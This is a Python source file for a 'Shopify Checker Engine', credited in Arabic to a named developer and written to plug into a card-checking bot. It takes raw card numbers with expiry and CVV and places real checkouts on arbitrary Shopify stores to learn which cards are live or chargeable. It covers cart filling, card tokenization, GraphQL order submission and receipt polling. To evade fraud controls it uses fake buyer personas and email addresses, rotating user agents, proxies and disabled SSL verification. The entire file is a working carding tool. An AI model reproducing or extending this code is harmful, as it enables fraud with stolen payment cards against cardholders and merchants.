"""
╔══════════════════════════════════════════════════════════════════════╗
║  SHOPIFY CHECKER ENGINE v5                                            ║
║  محرك فحص Shopify Payments — متوافق مع بوت الفحص                     ║
║  المطور: Eng Obeida Hamdan © 2024                                    ║
╚══════════════════════════════════════════════════════════════════════╝

الإصلاحات المدمجة:
  #1  POLLS=15 · #2  CHECK_TIMEOUT=90 · #3  http2=False
  #4  Connection: close · #5  3 محاولات GraphQL · #6  DirectPaymentGateway
  #7  pmi fallback · #8  _pick_variant · #9  5 محاولات cart
  #10 422 → SKIPPED · #11 CheckpointDenied → ERROR · #12 FailedReceipt فارغ → ERROR
  #13 parse_card يرفض yy=8 · #14 mode=check → LIVE · #15 classify_simple
  #16 _find_pmi_in_json · #17 AJAX + JSON endpoints
"""

from __future__ import annotations

import asyncio
import os
import random
import re
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

import httpx

# ============================================================ ثوابت عامة
CREDIT = os.getenv("CREDIT_TEXT", "Shopify Engine v5")

TIMEOUT      = float(os.getenv("SHOPIFY_TIMEOUT", "90"))
POLLS        = int(os.getenv("SHOPIFY_POLLS", "15"))
POLL_DELAY   = float(os.getenv("SHOPIFY_POLL_DELAY", "3"))
VERIFY_SSL   = os.getenv("SHOPIFY_VERIFY_SSL", "false").lower() == "true"
HTTP2        = os.getenv("SHOPIFY_HTTP2", "false").lower() == "true"

SUCCESS = ("CHARGED", "APPROVED", "LIVE", "3DS")
ALL_STATUSES = ("CHARGED", "APPROVED", "LIVE", "3DS", "DECLINED", "ERROR", "SKIPPED")

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

HTML_ACCEPT = (
    "text/html,application/xhtml+xml,application/xml;q=0.9,"
    "image/avif,image/webp,image/apng,*/*;q=0.8"
)

SESSION_ENDPOINTS = (
    "https://deposit.us.shopifycs.com/sessions",
    "https://checkout.pci.shopifyinc.com/sessions",
    "https://checkout.shopifycs.com/sessions",
)

SOFT_ERRORS = {
    "TAX_NEW_TAX_MUST_BE_ACCEPTED",
    "WAITING_PENDING_TERMS",
    "TAX_TERMS_NOT_ACCEPTED",
    "TERMS_NOT_ACCEPTED",
}

PERSONAS = (
    ("John",    "Smith",   "123 Main St",  "Portland", "ME", "04101", "2075550199"),
    ("Emily",   "Johnson", "456 Oak Ave",  "Portland", "ME", "04102", "2075550144"),
    ("Alex",    "Williams","789 Pine Rd",  "Portland", "ME", "04103", "2075550177"),
    ("Sarah",   "Brown",   "321 Elm St",   "Bangor",   "ME", "04401", "2075550123"),
    ("Michael", "Garcia",  "654 Maple Dr", "Lewiston", "ME", "04240", "2075550155"),
)

GRAPHQL_SUBMIT = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,"
    "$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,"
    "$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken "
    "metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult "
    "analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError"
    "{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl "
    "queueToken __typename}...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated "
    "__typename}__typename}__typename}__typename}"
)

GRAPHQL_POLL = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,"
    "sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl "
    "orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay "
    "__typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect "
    "url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed"
    "{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)


# ============================================================ دوال مساعدة عامة
def _ua() -> str:
    return random.choice(UAS)


def find_between(s: str, start: str, end: str) -> str:
    try:
        if start in s and end in s:
            return s.split(start, 1)[1].split(end, 1)[0]
    except Exception:
        pass
    return ""


def clean_site(site: str) -> str:
    s = str(site).strip().rstrip("/")
    if not s.startswith(("http://", "https://")):
        s = "https://" + s
    return s


def parse_card(raw: str) -> Optional[Tuple[str, str, str, str]]:
    if not raw:
        return None
    s = (str(raw).strip()
         .replace(" ", "").replace("/", "|").replace(":", "|")
         .replace(",", "|").replace(";", "|").replace("\t", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if not cc.isdigit() or not 12 <= len(cc) <= 19:
        return None
    if not mm.isdigit() or not 1 <= int(mm) <= 12:
        return None
    mm = mm.zfill(2)
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        return None
    if not cvv.isdigit() or not 3 <= len(cvv) <= 4:
        return None
    return cc, mm, yy, cvv


def mask(card: str) -> str:
    s = str(card).replace(" ", "")
    num = re.split(r"[|/,;:]", s)[0]
    if len(num) < 10:
        return s
    return f"{num[:6]}{'x' * (len(num) - 10)}{num[-4:]}"


def persona() -> Dict[str, str]:
    f, l, a1, city, st, zp, ph = random.choice(PERSONAS)
    email = f"{f.lower()}.{l.lower()}{random.randint(1, 9999)}@gmail.com"
    return {
        "fname": f, "lname": l, "email": email, "phone": ph,
        "add1": a1, "city": city, "state_short": st, "zip": zp,
    }


def _json_or_text(resp: httpx.Response) -> Any:
    try:
        return resp.json()
    except Exception:
        return resp.text


def _decline_text(resp: httpx.Response) -> str:
    data = _json_or_text(resp)
    if isinstance(data, dict):
        errs = data.get("errors")
        if isinstance(errs, dict):
            out: List[str] = []
            for v in errs.values():
                out += [str(x) for x in v] if isinstance(v, list) else [str(v)]
            if out:
                return " | ".join(out)[:160]
        if isinstance(errs, list):
            return " | ".join(str(x) for x in errs)[:160]
        if data.get("message"):
            return str(data["message"])[:160]
    return f"HTTP {resp.status_code}"


# ============================================================ DirectPaymentGateway
def extract_direct_payment_gateway(html: str) -> Tuple[Optional[str], Optional[str]]:
    """
    يستخرج gid://shopify/DirectPaymentGateway/xxx من HTML.
    هذه هي الطريقة الجديدة في Shopify Checkout One (2024+):
    بدلاً من paymentMethodIdentifier (pm_xxx)،
    نستخدم gid://shopify/DirectPaymentGateway/xxx مباشرة.
    """
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?name&quot;:&quot;([^&]+)&quot;',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?"name"\s*:\s*"([^"]+)"',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(r'gid://shopify/DirectPaymentGateway/(\d+)', html)
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", "shopify_payments"
    return None, None


def _find_pmi_in_json(data: Any) -> Optional[str]:
    """يبحث عن paymentMethodIdentifier في أي عمق من JSON."""
    if isinstance(data, dict):
        for k, v in data.items():
            if k == "paymentMethodIdentifier" and isinstance(v, str) and v:
                return v
            result = _find_pmi_in_json(v)
            if result:
                return result
    elif isinstance(data, list):
        for item in data:
            result = _find_pmi_in_json(item)
            if result:
                return result
    return None


def _pick_variant(products: List[Dict]) -> Optional[Dict]:
    """يختار أول متغير متاح للشراء من أي منتج."""
    for p in products:
        for v in p.get("variants") or []:
            if v.get("available", True) and v.get("id"):
                return {"product": p, "variant": v}
    return None


# ============================================================ المحرك
class ShopifyChecker:
    """
    متوافق مع البوت:
        CHECKER.check(site, cc, mm, yy, cvv, mode="charge", proxy=None, log=...)
        → يعيد dict بـ keys: status, message, order, price, card, site, proxy, elapsed
    """

    def __init__(self, timeout: Optional[float] = None):
        self.timeout = timeout or TIMEOUT

    # -------------------------------------------------------- helpers
    @staticmethod
    def _res(status: str, message: str = "", **extra) -> Dict[str, Any]:
        d = {
            "status": status,
            "message": message or "-",
            "order": None,
            "price": None,
            "card": "",
            "site": "",
            "proxy": "direct",
            "elapsed": 0,
        }
        d.update(extra)
        return d

    @staticmethod
    def _log(log, msg: str) -> None:
        if callable(log):
            try:
                log(f"[shopify] {msg}")
            except Exception:
                pass

    def _client(self, proxy: Optional[str]) -> httpx.AsyncClient:
        kw = dict(
            follow_redirects=True,
            timeout=self.timeout,
            verify=VERIFY_SSL,
            http2=HTTP2,
        )
        hd = {"user-agent": _ua(), "accept-language": "en-US,en;q=0.9"}
        if proxy:
            try:
                return httpx.AsyncClient(proxy=proxy, headers=hd, **kw)
            except TypeError:
                return httpx.AsyncClient(proxies=proxy, headers=hd, **kw)
        return httpx.AsyncClient(headers=hd, **kw)

    # -------------------------------------------------------- public
    async def check(
        self,
        site: str,
        cc: str,
        mm: str,
        yy: str,
        cvv: str,
        mode: str = "charge",
        proxy: Optional[str] = None,
        log=None,
    ) -> Dict[str, Any]:
        t0 = time.time()
        site = clean_site(site)
        card_str = f"{cc}|{mm}|{yy}|{cvv}"
        try:
            async with self._client(proxy) as s:
                res = await self._flow(s, site, cc, mm, yy, cvv, mode, log)
        except httpx.TimeoutException:
            res = self._res("ERROR", "Timeout")
        except httpx.RemoteProtocolError:
            res = self._res("ERROR", "GraphQL RemoteProtocolError")
        except httpx.HTTPError as e:
            res = self._res("ERROR", f"HTTP {type(e).__name__}")
        except Exception as e:
            res = self._res("ERROR", type(e).__name__)

        res.update(
            card=card_str,
            site=site,
            proxy=proxy or "direct",
            elapsed=round(time.time() - t0, 2),
        )
        return res

    # -------------------------------------------------------- tokens
    @staticmethod
    def _extract_tokens(html_body: str) -> Dict[str, Optional[str]]:
        body = html_body

        # 1) session_token
        session_token = None
        for pat in (
            r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
            r'"serialized-sessionToken"\s*:\s*"([^"]+)"',
            r'name="serialized-sessionToken"\s+content="([^"]+)"',
            r'\\"serialized-sessionToken\\"\s*:\s*\\"([^\\"]+)\\"',
        ):
            m = re.search(pat, body)
            if m:
                session_token = m.group(1)
                break

        def pick(key: str) -> Optional[str]:
            for pat in (
                rf'{key}&quot;:&quot;([^&]+)&quot;',
                rf'"{key}"\s*:\s*"([^"]+)"',
                rf'{key}":\s*"([^"]+)"',
                rf'\\"{key}\\"\s*:\s*\\"([^\\"]+)\\"',
                rf'{key}["\']?\s*[:=]\s*["\']([^"\']+)["\']',
            ):
                mm = re.search(pat, body)
                if mm:
                    return mm.group(1)
            return None

        pmi = pick("paymentMethodIdentifier")
        if not pmi:
            m = re.search(r'"paymentMethodIdentifier"\s*:\s*"([^"]+)"', body)
            if m:
                pmi = m.group(1)
        if not pmi:
            m = re.search(r'paymentMethodIdentifier["\']?\s*[:=]\s*["\']([^"\']+)["\']', body)
            if m:
                pmi = m.group(1)

        # DirectPaymentGateway fallback
        gateway_gid = None
        gateway_name = None
        if not pmi:
            gateway_gid, gateway_name = extract_direct_payment_gateway(body)
            if gateway_gid:
                pmi = gateway_gid

        return {
            "session_token": session_token,
            "queue_token": pick("queueToken"),
            "stable_id": pick("stableId"),
            "pmi": pmi,
            "gateway_gid": gateway_gid,
            "gateway_name": gateway_name,
        }

    # -------------------------------------------------------- flow
    async def _flow(
        self,
        s: httpx.AsyncClient,
        site: str,
        cc: str,
        mm: str,
        yy: str,
        cvv: str,
        mode: str,
        log,
    ) -> Dict[str, Any]:
        L = lambda m: self._log(log, m)
        h = {"accept": HTML_ACCEPT, "user-agent": _ua()}
        host = urlparse(site).netloc

        # 1) منتجات — اجلب 50 لاختيار متغير متاح
        try:
            pr = await s.get(f"{site}/products.json?limit=50", headers=h)
            pdata = _json_or_text(pr)
            products = (pdata or {}).get("products") if isinstance(pdata, dict) else None
            if not products:
                return self._res("ERROR", "No products")
        except Exception as e:
            return self._res("ERROR", f"No products ({type(e).__name__})")

        picked = _pick_variant(products)
        if not picked:
            return self._res("SKIPPED", "No available variant")

        product = picked["product"]
        variant = picked["variant"]
        vid = variant["id"]
        handle = product["handle"]
        price = str(variant.get("price") or "")

        currency = ""
        try:
            cj0 = await s.get(f"{site}/cart.js", headers=h)
            c0 = _json_or_text(cj0)
            if isinstance(c0, dict):
                currency = c0.get("currency") or ""
        except Exception:
            pass
        price_txt = f"{price} {currency}".strip() if price else None
        L(f"product={handle} variant={vid} price={price_txt}")

        # 2) سلة — جرّب 5 متغيرات
        added = False
        last_cart_err = ""
        tried = 0
        for p in products[:10]:
            if tried >= 5:
                break
            for v in p.get("variants") or []:
                if not v.get("available", True) or not v.get("id"):
                    continue
                tried += 1
                try:
                    ar = await s.post(
                        f"{site}/cart/add.js",
                        headers={
                            **h,
                            "content-type": "application/x-www-form-urlencoded",
                            "x-requested-with": "XMLHttpRequest",
                        },
                        data={"id": str(v["id"]), "quantity": "1",
                              "form_type": "product"},
                    )
                except Exception as e:
                    last_cart_err = f"Cart {type(e).__name__}"
                    continue
                if ar.status_code == 200:
                    variant = v
                    product = p
                    vid = v["id"]
                    handle = p["handle"]
                    price = str(v.get("price") or "")
                    price_txt = f"{price} {currency}".strip() if price else None
                    added = True
                    break
                last_cart_err = f"Cart add {ar.status_code}"
            if added:
                break

        if not added:
            status = "SKIPPED" if "422" in last_cart_err else "ERROR"
            return self._res(status, last_cart_err or "Cart add failed",
                             price=price_txt)

        try:
            cart = _json_or_text(await s.get(f"{site}/cart.js", headers=h))
        except Exception:
            return self._res("ERROR", "Cart read", price=price_txt)
        if not isinstance(cart, dict):
            return self._res("ERROR", "Cart JSON invalid", price=price_txt)

        token = cart.get("token")
        if not token:
            return self._res("ERROR", "No cart token", price=price_txt)

        # 3) checkout
        co_h = {
            **h,
            "content-type": "application/x-www-form-urlencoded",
            "origin": site,
            "referer": f"{site}/cart",
        }
        try:
            await s.get(f"{site}/checkout", headers=co_h)
            body_resp = await s.post(
                f"{site}/cart", headers=co_h,
                data={"checkout": "", "updates[]": "1"},
            )
        except Exception as e:
            return self._res("ERROR", f"Checkout {type(e).__name__}", price=price_txt)

        body = body_resp.text
        tokens = self._extract_tokens(body)

        # محاولات إضافية إذا pmi فارغ
        if not tokens["pmi"]:
            for extra_h in (
                {"accept": "application/json", "x-requested-with": "XMLHttpRequest"},
                {"accept": "text/html", "x-shopify-checkout": "1"},
                {"accept": "application/json", "x-shopify-checkout-one": "1"},
            ):
                try:
                    r2 = await s.get(f"{site}/checkout", headers={**co_h, **extra_h})
                    if r2.status_code == 200:
                        t2 = self._extract_tokens(r2.text)
                        for k in ("session_token", "queue_token", "stable_id", "pmi"):
                            if not tokens.get(k) and t2.get(k):
                                tokens[k] = t2[k]
                        if tokens["pmi"]:
                            break
                except Exception:
                    continue

            if not tokens["pmi"]:
                try:
                    jr_json = await s.get(f"{site}/checkouts/{token}.json",
                                          headers={**co_h, "accept": "application/json"})
                    if jr_json.status_code == 200:
                        pmi_found = _find_pmi_in_json(_json_or_text(jr_json))
                        if pmi_found:
                            tokens["pmi"] = pmi_found
                except Exception:
                    pass

            if not tokens["pmi"]:
                try:
                    jr_cart = await s.post(f"{site}/cart/checkout.json",
                                           headers={**co_h, "accept": "application/json"})
                    if jr_cart.status_code == 200:
                        pmi_found = _find_pmi_in_json(_json_or_text(jr_cart))
                        if pmi_found:
                            tokens["pmi"] = pmi_found
                except Exception:
                    pass

        if not tokens["session_token"]:
            return self._res("ERROR", "No session token", price=price_txt)
        if not tokens["stable_id"]:
            return self._res("ERROR", "No stable id", price=price_txt)
        if not tokens["pmi"]:
            return self._res("SKIPPED", "No paymentMethodIdentifier & no DirectPaymentGateway",
                             price=price_txt)

        session_token = tokens["session_token"]
        queue_token = tokens["queue_token"] or ""
        stable_id = tokens["stable_id"]
        pmi = tokens["pmi"]
        L(f"tokens ok: stable={stable_id[:8]}... pmi={pmi[:40]}")

        if tokens.get("gateway_gid"):
            L(f"DirectPaymentGateway: {pmi} (name={tokens.get('gateway_name')})")

        p = persona()
        address = {
            "address1": p["add1"],
            "address2": "",
            "city": p["city"],
            "countryCode": "US",
            "postalCode": p["zip"],
            "company": "",
            "firstName": p["fname"],
            "lastName": p["lname"],
            "zoneCode": p["state_short"],
            "phone": p["phone"],
        }

        # 4) tokenize card
        sessionid = None
        last_err = ""
        for ep in SESSION_ENDPOINTS:
            try:
                jr = await s.post(
                    ep,
                    headers={
                        "authority": urlparse(ep).netloc,
                        "accept": "application/json",
                        "content-type": "application/json",
                        "origin": "https://checkout.shopifycs.com",
                        "referer": "https://checkout.shopifycs.com/",
                        "user-agent": _ua(),
                    },
                    json={
                        "credit_card": {
                            "number": cc,
                            "month": mm,
                            "year": yy,
                            "verification_value": cvv,
                            "name": f"{p['fname']} {p['lname']}",
                        },
                        "payment_session_scope": host,
                    },
                )
                if jr.status_code == 200:
                    jdata = _json_or_text(jr)
                    if isinstance(jdata, dict) and jdata.get("id"):
                        sessionid = jdata["id"]
                        L(f"session ok via {ep}")
                        break
                else:
                    last_err = _decline_text(jr)
                    L(f"session {ep} -> {jr.status_code} {last_err}")
            except Exception as e:
                last_err = type(e).__name__

        if not sessionid:
            low = (last_err or "").lower()
            is_card = any(k in low for k in (
                "declin", "invalid", "expired", "insufficient",
                "cvv", "number", "card", "funds", "do not honor", "fraud",
            ))
            status = "DECLINED" if is_card else "ERROR"
            return self._res(status, last_err or "Session failed", price=price_txt)

        if mode == "check":
            return self._res("LIVE", "Session created (not charged)",
                             price=price_txt)

        await asyncio.sleep(1)

        # 5) GraphQL submit — مع إصلاحات
        gql = f"{site}/checkouts/unstable/graphql"
        gh = {
            "authority": host,
            "accept": "application/json",
            "content-type": "application/json",
            "origin": site,
            "referer": f"{site}/",
            "user-agent": _ua(),
            "x-checkout-one-session-token": session_token,
            "x-checkout-web-deploy-stage": "production",
            "x-checkout-web-server-handling": "fast",
            "x-checkout-web-source-id": token,
            "connection": "close",
        }

        receipt_id: Optional[str] = None
        for attempt in range(3):
            payload = self._build_submit_payload(
                site=site, token=token, session_token=session_token,
                queue_token=queue_token, stable_id=stable_id,
                pmi=pmi, sessionid=sessionid, vid=vid,
                address=address, currency=currency or "USD",
                persona=p,
            )
            try:
                gr = await asyncio.wait_for(
                    s.post(gql, headers=gh, json=payload, timeout=90.0),
                    timeout=90.0,
                )
            except asyncio.TimeoutError:
                L(f"GraphQL timeout (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", "GraphQL timeout", price=price_txt)
            except httpx.RemoteProtocolError:
                L(f"GraphQL RemoteProtocolError (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", "GraphQL RemoteProtocolError", price=price_txt)
            except Exception as e:
                L(f"GraphQL {type(e).__name__} (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", f"GraphQL {type(e).__name__}", price=price_txt)

            if gr.status_code != 200:
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("ERROR", f"GraphQL {gr.status_code}", price=price_txt)

            gdata = _json_or_text(gr)
            if not isinstance(gdata, dict):
                return self._res("ERROR", "GraphQL parse", price=price_txt)

            comp = (gdata.get("data") or {}).get("submitForCompletion") or {}
            tn = comp.get("__typename") or ""
            L(f"submit -> {tn} (attempt {attempt + 1})")

            if comp.get("receipt"):
                receipt_id = comp["receipt"].get("id")

            if tn == "SubmitFailed":
                reason = str(comp.get("reason") or "Failed")
                status = "ERROR" if reason == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, reason, price=price_txt)

            if tn == "Throttled":
                wait = comp.get("pollAfter") or 2
                L(f"throttled, waiting {wait}s")
                try:
                    wait_f = min(float(wait), 10.0)
                except Exception:
                    wait_f = 2.0
                await asyncio.sleep(wait_f)
                if attempt < 2:
                    continue
                if receipt_id:
                    break
                return self._res("ERROR", "Throttled after retries", price=price_txt)

            if tn == "CheckpointDenied":
                return self._res("ERROR", "Checkpoint denied", price=price_txt)

            if comp.get("errors"):
                codes = [e.get("code") for e in comp["errors"] if e.get("code")]
                msgs = [e.get("localizedMessage") for e in comp["errors"]
                        if e.get("localizedMessage")]
                hard = [c for c in codes if c not in SOFT_ERRORS]
                if hard:
                    if any(c == "GENERIC_ERROR" for c in hard):
                        if attempt < 2:
                            L("GENERIC_ERROR → retry")
                            await asyncio.sleep(2)
                            continue
                        return self._res("ERROR", "GENERIC_ERROR", price=price_txt)
                    return self._res("DECLINED", " | ".join(hard)[:160], price=price_txt)
                if msgs:
                    last_err = " | ".join(msgs)[:160]
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("DECLINED", last_err or "Soft errors", price=price_txt)

            if receipt_id:
                break

        if not receipt_id:
            return self._res("ERROR", "No receipt", price=price_txt)

        # 6) poll
        return await self._poll_receipt(
            s, gql, gh, receipt_id, session_token, price_txt, log,
        )

    # -------------------------------------------------------- poll
    async def _poll_receipt(
        self,
        s: httpx.AsyncClient,
        gql: str,
        gh: Dict[str, str],
        receipt_id: str,
        session_token: str,
        price_txt: Optional[str],
        log,
    ) -> Dict[str, Any]:
        L = lambda m: self._log(log, m)
        poll = {
            "query": GRAPHQL_POLL,
            "variables": {"receiptId": receipt_id, "sessionToken": session_token},
            "operationName": "PollForReceipt",
        }
        for i in range(POLLS):
            await asyncio.sleep(POLL_DELAY)
            try:
                prr = await s.post(gql, headers=gh, json=poll)
                if prr.status_code != 200:
                    continue
                pdata = _json_or_text(prr)
                if not isinstance(pdata, dict):
                    continue
                rec = (pdata.get("data") or {}).get("receipt") or {}
            except Exception as e:
                L(f"poll {i + 1} error: {type(e).__name__}")
                continue

            tn = rec.get("__typename") or ""
            L(f"poll {i + 1} -> {tn}")

            if tn == "ProcessedReceipt" or rec.get("orderIdentity"):
                oid = (rec.get("orderIdentity") or {}).get("id", "N/A")
                return self._res("CHARGED", f"Order {oid}",
                                 order=oid, price=price_txt)

            if tn == "ActionRequiredReceipt":
                return self._res("3DS", "3D Secure required", price=price_txt)

            if tn == "FailedReceipt":
                err = rec.get("processingError")
                if not isinstance(err, dict) or not err.get("code"):
                    return self._res("ERROR", "Unknown processing error",
                                     price=price_txt)
                code = str(err.get("code"))
                msg = str(err.get("messageUntranslated") or code)
                status = "ERROR" if code == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, msg[:160], price=price_txt)

            if tn == "ProcessingReceipt":
                delay = rec.get("pollDelay")
                if isinstance(delay, (int, float)) and delay > 0:
                    await asyncio.sleep(min(delay, 5))

        return self._res("ERROR", "Poll timeout (may still process)", price=price_txt)

    # -------------------------------------------------------- payload
    @staticmethod
    def _build_submit_payload(
        *,
        site: str,
        token: str,
        session_token: str,
        queue_token: str,
        stable_id: str,
        pmi: str,
        sessionid: str,
        vid: Any,
        address: Dict[str, str],
        currency: str,
        persona: Dict[str, str],
    ) -> Dict[str, Any]:
        page_id = (
            f"{random.randint(0x10000000, 0xFFFFFFFF):08x}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0x4FFF):04X}-"
            f"{random.randint(0x100000000000, 0xFFFFFFFFFFFF):012X}"
        )
        return {
            "query": GRAPHQL_SUBMIT,
            "variables": {
                "input": {
                    "checkpointData": None,
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments": {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {
                                "lines": [{"stableId": stable_id}],
                            },
                            "destination": {"streetAddress": address},
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"any": True},
                            "destinationChanged": True,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                    },
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {
                                "productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{vid}",
                                    "variantId": f"gid://shopify/ProductVariant/{vid}",
                                    "properties": [],
                                    "sellingPlanId": None,
                                    "sellingPlanDigest": None,
                                },
                            },
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "lineComponentsSource": None,
                            "lineComponents": [],
                        }],
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "paymentMethodIdentifier": pmi,
                                    "sessionId": sessionid,
                                    "billingAddress": {"streetAddress": address},
                                    "cardSource": None,
                                },
                            },
                            "amount": {"any": True},
                            "dueAt": None,
                        }],
                        "billingAddress": {"streetAddress": address},
                    },
                    "buyerIdentity": {
                        "buyerIdentity": {
                            "presentmentCurrency": currency,
                            "countryCode": "US",
                        },
                        "contactInfoV2": {
                            "emailOrSms": {
                                "value": persona["email"],
                                "emailOrSmsChanged": False,
                            },
                        },
                        "marketingConsent": [
                            {"email": {"value": persona["email"]}}
                        ],
                        "shopPayOptInPhone": {"countryCode": "US"},
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {
                            "value": {"amount": "0", "currencyCode": currency},
                        },
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None,
                        "signatureUuid": None,
                        "lineItemScriptChanges": [],
                        "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "attemptToken": f"{token}-{random.random()}",
                "metafields": [],
                "analytics": {
                    "requestUrl": f"{site}/checkouts/cn/{token}",
                    "pageId": page_id,
                },
            },
            "operationName": "SubmitForCompletion",
        }
